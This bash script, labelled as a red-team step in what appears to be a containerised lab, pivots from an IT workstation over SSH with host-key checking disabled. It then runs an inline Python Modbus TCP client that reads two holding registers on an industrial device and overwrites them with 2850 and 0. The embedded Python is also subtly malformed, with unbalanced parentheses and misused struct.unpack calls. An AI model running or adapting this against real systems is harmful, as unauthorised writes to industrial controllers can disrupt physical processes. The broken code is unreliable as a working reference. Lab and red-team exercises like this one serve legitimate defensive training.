#!/usr/bin/env bash
set -euo pipefail
echo "[RED TEAM] Executing network pivot strictly from inside it-workstation (172.28.10.10)..."
docker exec it-workstation ssh -o BatchMode=yes -o ConnectTimeout=3 -o StrictHostKeyChecking=no otadmin@172.28.10.20 "python3 -c \"import socket,struct,time; s=socket.create_connection(('172.28.30.30',502),3); req=lambda t,f,a,b:(s.sendall(struct.pack('>HHHBBHH',t,0,6,1,f,a,b)),time.sleep(0.1),s.recv(1024))[2]; print('Before Write HR[0..1]:',struct.unpack('>HH'),req(1,3,0,2)[9:13])); req(2,6,0,2850); req(3,6,1,0); print('After Write  HR[0..1]:',struct.unpack('>HH'),req(4,3,0,2)[9:13])); s.close()\""
